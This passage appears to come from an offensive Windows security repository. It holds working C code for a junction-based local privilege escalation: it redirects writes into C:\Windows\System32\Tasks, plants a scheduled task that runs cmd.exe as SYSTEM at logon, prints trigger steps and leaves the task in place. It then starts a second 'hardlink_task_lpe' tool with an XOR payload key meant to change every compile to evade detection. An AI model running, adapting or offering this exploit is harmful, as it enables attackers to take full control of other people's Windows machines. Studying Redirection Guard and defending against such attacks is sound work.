# offensive-windows-boundaries (continued - part 33)

Attack flow (the pattern Redirection Guard kills):

1. Attacker (Medium IL) finds: SERVICE writes to C:\ProgramData\VulnApp\output.log
2. Attacker deletes C:\ProgramData\VulnApp\ directory
3. Attacker creates junction: C:\ProgramData\VulnApp\ -> C:\Windows\System32\
4. Service writes "output.log" -> actually writes C:\Windows\System32\output.log
5. If output.log content is controllable -> arbitrary write to System32
6. DLL plant / config overwrite / scheduled task modification -> SYSTEM shell

Task Scheduler writes to: C:\Windows\System32\Tasks\
Attack vector:
1. Create junction: C:\Users\Public\EvilTasks -> C:\Windows\System32\Tasks
2. Trigger Task Scheduler to write through our junction
3. If successful, we can plant malicious scheduled tasks
4. Tasks run as SYSTEM -> full privilege escalation

This test demonstrates both the junction creation and verification
of whether Redirection Guard blocks the write operation.
*/

// NTFS junction creation via DeviceIoControl
typedef struct _REPARSE_DATA_BUFFER {
    ULONG  ReparseTag;
    USHORT ReparseDataLength;
    USHORT Reserved;
    union {
        struct {
            USHORT SubstituteNameOffset;
            USHORT SubstituteNameLength;
            USHORT PrintNameOffset;
            USHORT PrintNameLength;
            ULONG  Flags;
            WCHAR  PathBuffer[1];
        } SymbolicLinkReparseBuffer;
        struct {
            USHORT SubstituteNameOffset;
            USHORT SubstituteNameLength;
            USHORT PrintNameOffset;
            USHORT PrintNameLength;
            WCHAR  PathBuffer[1];
        } MountPointReparseBuffer;
    };
} REPARSE_DATA_BUFFER;

// SDK already defines these in newer versions, but define if missing
#ifndef REPARSE_DATA_BUFFER_HEADER_SIZE
#define REPARSE_DATA_BUFFER_HEADER_SIZE FIELD_OFFSET(REPARSE_DATA_BUFFER, MountPointReparseBuffer)
#endif

// Check if a service has Redirection Guard enforced
typedef BOOL (WINAPI *GetProcessMitigationPolicy_t)(
    HANDLE hProcess,
    PROCESS_MITIGATION_POLICY MitigationPolicy,
    PVOID lpBuffer,
    SIZE_T dwLength
);

BOOL IsServiceProtected(const WCHAR* serviceName) {
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return FALSE;

    SC_HANDLE svc = OpenServiceW(scm, serviceName, SERVICE_QUERY_STATUS);
    if (!svc) {
        CloseServiceHandle(scm);
        return FALSE;
    }

    SERVICE_STATUS_PROCESS ssp;
    DWORD bytesNeeded;
    QueryServiceStatusEx(svc, SC_STATUS_PROCESS_INFO, (LPBYTE)&ssp,
                         sizeof(ssp), &bytesNeeded);

    CloseServiceHandle(svc);
    CloseServiceHandle(scm);

    if (ssp.dwProcessId == 0) return FALSE;

    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, ssp.dwProcessId);
    if (!hProcess) return FALSE;

    GetProcessMitigationPolicy_t pGetPolicy = (GetProcessMitigationPolicy_t)
        GetProcAddress(GetModuleHandleA("kernel32.dll"), "GetProcessMitigationPolicy");

    PROCESS_MITIGATION_REDIRECTION_TRUST_POLICY policy = {0};
    BOOL protected = FALSE;

    if (pGetPolicy && pGetPolicy(hProcess, ProcessRedirectionTrustPolicy,
                                  &policy, sizeof(policy))) {
        protected = policy.EnforceRedirectionTrust;
    }

    CloseHandle(hProcess);
    return protected;
}

BOOL CreateJunction(const WCHAR* junctionDir, const WCHAR* targetDir) {
    // Create the junction directory first
    if (!CreateDirectoryW(junctionDir, NULL)) {
        DWORD err = GetLastError();
        if (err != ERROR_ALREADY_EXISTS) {
            printf("[-] Cannot create directory: %d\n", err);
            return FALSE;
        }
    }

    HANDLE hDir = CreateFileW(
        junctionDir,
        GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL,
        OPEN_EXISTING,
        FILE_FLAG_BACKUP_SEMANTICS | FILE_FLAG_OPEN_REPARSE_POINT,
        NULL
    );

    if (hDir == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot open directory: %d\n", GetLastError());
        return FALSE;
    }

    // Build the junction target path (must be NT path format)
    WCHAR ntTarget[MAX_PATH * 2];
    swprintf(ntTarget, MAX_PATH * 2, L"\\??\\%s", targetDir);
    USHORT targetLen = (USHORT)(wcslen(ntTarget) * sizeof(WCHAR));

    // Allocate reparse data buffer
    USHORT reparseSize = (USHORT)(FIELD_OFFSET(REPARSE_DATA_BUFFER,
        MountPointReparseBuffer.PathBuffer) + targetLen + sizeof(WCHAR) * 2);

    REPARSE_DATA_BUFFER* rdb = (REPARSE_DATA_BUFFER*)calloc(1, reparseSize + 128);
    rdb->ReparseTag = IO_REPARSE_TAG_MOUNT_POINT;
    rdb->ReparseDataLength = reparseSize -
        FIELD_OFFSET(REPARSE_DATA_BUFFER, MountPointReparseBuffer);
    rdb->MountPointReparseBuffer.SubstituteNameOffset = 0;
    rdb->MountPointReparseBuffer.SubstituteNameLength = targetLen;
    rdb->MountPointReparseBuffer.PrintNameOffset = targetLen + sizeof(WCHAR);
    rdb->MountPointReparseBuffer.PrintNameLength = 0;
    memcpy(rdb->MountPointReparseBuffer.PathBuffer, ntTarget, targetLen);

    DWORD bytesReturned;
    BOOL result = DeviceIoControl(
        hDir,
        FSCTL_SET_REPARSE_POINT,
        rdb,
        reparseSize,
        NULL, 0,
        &bytesReturned,
        NULL
    );

    free(rdb);
    CloseHandle(hDir);

    if (result) {
        printf("[+] Junction created: %ls -> %ls\n",
               junctionDir, targetDir);
    } else {
        printf("[-] Junction creation failed: %d\n", GetLastError());
    }

    return result;
}

void DeleteJunction(const WCHAR* junctionDir) {
    HANDLE hDir = CreateFileW(
        junctionDir,
        GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL,
        OPEN_EXISTING,
        FILE_FLAG_BACKUP_SEMANTICS | FILE_FLAG_OPEN_REPARSE_POINT,
        NULL
    );

    if (hDir == INVALID_HANDLE_VALUE) return;

    REPARSE_DATA_BUFFER rdb = {0};
    rdb.ReparseTag = IO_REPARSE_TAG_MOUNT_POINT;

    DWORD bytesReturned;
    DeviceIoControl(hDir, FSCTL_DELETE_REPARSE_POINT, &rdb,
                    REPARSE_DATA_BUFFER_HEADER_SIZE, NULL, 0,
                    &bytesReturned, NULL);

    CloseHandle(hDir);
    RemoveDirectoryW(junctionDir);
}

BOOL TestRedirectedWrite(const WCHAR* junctionDir, const WCHAR* targetDir) {
    // Attempt to write a file through the junction
    WCHAR filePath[MAX_PATH];
    swprintf(filePath, MAX_PATH, L"%s\\rg_test_probe.txt", junctionDir);

    printf("[*] Attempting write through junction: %ls\n", filePath);

    HANDLE hFile = CreateFileW(
        filePath,
        GENERIC_WRITE,
        0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );

    if (hFile != INVALID_HANDLE_VALUE) {
        const char* data = "Redirection Guard test probe - if you see this in System32, RG failed!\r\n";
        DWORD written;
        WriteFile(hFile, data, (DWORD)strlen(data), &written, NULL);
        CloseHandle(hFile);

        printf("[+] Write SUCCEEDED - Redirection Guard is NOT enforced\n");
        printf("[!] This system is VULNERABLE to symlink/junction LPE\n\n");

        // Verify the file actually landed in the target directory
        WCHAR actualPath[MAX_PATH];
        swprintf(actualPath, MAX_PATH, L"%s\\rg_test_probe.txt", targetDir);

        if (GetFileAttributesW(actualPath) != INVALID_FILE_ATTRIBUTES) {
            printf("[!] CONFIRMED: File written to target location: %ls\n", actualPath);
            printf("[!] Junction redirection was NOT blocked!\n");

            // Clean up
            DeleteFileW(actualPath);
            return TRUE;
        } else {
            printf("[?] File created but not found in target - unexpected behavior\n");
        }

        // Clean up junction-side file if it exists
        DeleteFileW(filePath);
        return TRUE;
    } else {
        DWORD err = GetLastError();
        if (err == ERROR_ACCESS_DENIED) {
            printf("[*] Write BLOCKED (Access Denied) - Redirection Guard is ACTIVE\n");
            printf("[+] This system is PROTECTED against this junction attack\n");
        } else {
            printf("[-] Write failed with error: %d\n", err);
        }
        return FALSE;
    }
}

void TestTaskSchedulerAttack() {
    printf("\n=============================================\n");
    printf("  ATTACK: Task Scheduler Junction\n");
    printf("=============================================\n\n");

    // Check if Task Scheduler is protected
    printf("[*] Checking Task Scheduler (Schedule) protection status...\n");
    BOOL protected = IsServiceProtected(L"Schedule");

    if (protected) {
        printf("[+] Task Scheduler has Redirection Guard ENFORCED\n");
        printf("[*] This attack will likely be blocked\n\n");
    } else {
        printf("[!] Task Scheduler has NO or AUDIT-only Redirection Guard\n");
        printf("[!] This attack may succeed!\n\n");
    }

    // Create a junction in a user-writable location
    WCHAR junctionPath[MAX_PATH];
    GetTempPathW(MAX_PATH, junctionPath);
    wcscat(junctionPath, L"TaskScheduler_Junction_Test");

    // Target: Windows Tasks directory (where scheduled tasks are stored)
    const WCHAR* targetPath = L"C:\\Windows\\System32\\Tasks";

    printf("[*] Creating junction to Task Scheduler directory:\n");
    printf("    Junction: %ls\n", junctionPath);
    printf("    Target:   %ls\n\n", targetPath);

    // Clean up any previous test
    DeleteJunction(junctionPath);

    if (CreateJunction(junctionPath, targetPath)) {
        printf("\n[*] Testing write through junction...\n");

        if (TestRedirectedWrite(junctionPath, targetPath)) {
            printf("\n[!!!] EXPLOITATION SUCCESSFUL [!!!]\n");
            printf("[!!!] We can write to C:\\Windows\\System32\\Tasks\n");
            printf("[!!!] Proceeding with FULL LPE demonstration...\n\n");

            // PHASE 3: Create malicious scheduled task
            printf("=== PHASE 3: Creating Malicious Scheduled Task ===\n\n");

            WCHAR taskPath[MAX_PATH];
            swprintf(taskPath, MAX_PATH, L"%s\\RG_LPE_Demo", junctionPath);

            // Malicious task XML - runs calc.exe as SYSTEM on logon
            const WCHAR* taskXML =
                L"<?xml version=\"1.0\" encoding=\"UTF-16\"?>\r\n"
                L"<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">\r\n"
                L"  <RegistrationInfo>\r\n"
                L"    <Description>Redirection Guard LPE Demonstration</Description>\r\n"
                L"  </RegistrationInfo>\r\n"
                L"  <Triggers>\r\n"
                L"    <LogonTrigger>\r\n"
                L"      <Enabled>true</Enabled>\r\n"
                L"    </LogonTrigger>\r\n"
                L"  </Triggers>\r\n"
                L"  <Principals>\r\n"
                L"    <Principal id=\"Author\">\r\n"
                L"      <UserId>S-1-5-18</UserId>\r\n"
                L"      <RunLevel>HighestAvailable</RunLevel>\r\n"
                L"    </Principal>\r\n"
                L"  </Principals>\r\n"
                L"  <Settings>\r\n"
                L"    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>\r\n"
                L"    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>\r\n"
                L"    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>\r\n"
                L"    <AllowHardTerminate>true</AllowHardTerminate>\r\n"
                L"    <StartWhenAvailable>true</StartWhenAvailable>\r\n"
                L"    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>\r\n"
                L"    <AllowStartOnDemand>true</AllowStartOnDemand>\r\n"
                L"    <Enabled>true</Enabled>\r\n"
                L"    <Hidden>false</Hidden>\r\n"
                L"  </Settings>\r\n"
                L"  <Actions Context=\"Author\">\r\n"
                L"    <Exec>\r\n"
                L"      <Command>C:\\Windows\\System32\\cmd.exe</Command>\r\n"
                L"      <Arguments>/c start calc.exe</Arguments>\r\n"
                L"    </Exec>\r\n"
                L"  </Actions>\r\n"
                L"</Task>\r\n";

            printf("[*] Writing malicious task XML through junction...\n");
            printf("    Task name: RG_LPE_Demo\n");
            printf("    Principal: NT AUTHORITY\\SYSTEM (S-1-5-18)\n");
            printf("    Trigger: User logon\n");
            printf("    Action: Launch calc.exe as SYSTEM\n\n");

            HANDLE hFile = CreateFileW(
                taskPath,
                GENERIC_WRITE,
                0, NULL,
                CREATE_ALWAYS,
                FILE_ATTRIBUTE_NORMAL,
                NULL
            );

            if (hFile != INVALID_HANDLE_VALUE) {
                DWORD written;
                // Write UTF-16 BOM
                BYTE bom[] = {0xFF, 0xFE};
                WriteFile(hFile, bom, 2, &written, NULL);

                // Write task XML
                DWORD bytesToWrite = (DWORD)(wcslen(taskXML) * sizeof(WCHAR));
                WriteFile(hFile, taskXML, bytesToWrite, &written, NULL);
                CloseHandle(hFile);

                printf("[+] Task XML written through junction\n");

                // Verify it landed in the real Tasks directory
                WCHAR realTaskPath[MAX_PATH];
                swprintf(realTaskPath, MAX_PATH, L"%s\\RG_LPE_Demo", targetPath);

                if (GetFileAttributesW(realTaskPath) != INVALID_FILE_ATTRIBUTES) {
                    printf("[+] Task file confirmed at: %ls\n\n", realTaskPath);

                    printf("[+] EXPLOITATION COMPLETE\n");
                    printf("[*] Malicious task planted in System32\\Tasks\n\n");

                    printf("To trigger the exploit:\n");
                    printf("  1. Log off and log back in (automatic)\n");
                    printf("  2. Or restart Task Scheduler: net stop schedule && net start schedule\n");
                    printf("  3. Or wait for Task Scheduler to rescan\n\n");

                    printf("To verify:\n");
                    printf("  schtasks /query /tn RG_LPE_Demo\n");
                    printf("  schtasks /run /tn RG_LPE_Demo\n\n");

                    printf("To cleanup:\n");
                    printf("  schtasks /delete /tn RG_LPE_Demo /f\n");
                    printf("  del C:\\Windows\\System32\\Tasks\\RG_LPE_Demo\n\n");

                    printf("[!] Task file left in place for testing\n");
                } else {
                    printf("[-] Task file not found - exploit failed\n");
                }
            } else {
                printf("[-] Failed to write task XML: %d\n", GetLastError());
            }
        } else {
            printf("\n[+] Attack blocked - Redirection Guard is working\n");
        }

        // Cleanup junction only
        DeleteJunction(junctionPath);
    }
}

void TestGenericJunction() {
    WCHAR tempDir[MAX_PATH];
    GetTempPathW(MAX_PATH, tempDir);
    wcscat(tempDir, L"rg_test_junction");

    const WCHAR* targetDir = L"C:\\Windows\\Temp";

    // Remove old test artifacts
    DeleteJunction(tempDir);

    printf("[*] Creating NTFS junction\n");
    printf("    Source: %ls\n", tempDir);
    printf("    Target: %ls\n\n", targetDir);

    if (CreateJunction(tempDir, targetDir)) {
        TestRedirectedWrite(tempDir, targetDir);
        DeleteJunction(tempDir);
    }
}

int main() {
    TestGenericJunction();

    TestTaskSchedulerAttack();
    return 0;
}
```

and

```c
// hardlink_task_lpe.c
// Compile: cl src\hardlink_task_lpe.c /Fe:bin\hardlink_task_lpe.exe /O2 advapi32.lib

#include <windows.h>
#include <stdio.h>

#pragma comment(lib, "advapi32.lib")

// XOR key - change this every compile
unsigned char xorKey[] = {'m', 'y', 'k', 'e', 'y', '2', '0', '2', '5'};
size_t keyLen = 9;

void xorDecrypt(unsigned char* data, size_t len) {
    for (size_t i = 0; i < len; i++) {
        data[i] ^= xorKey[i % keyLen];
    }
}
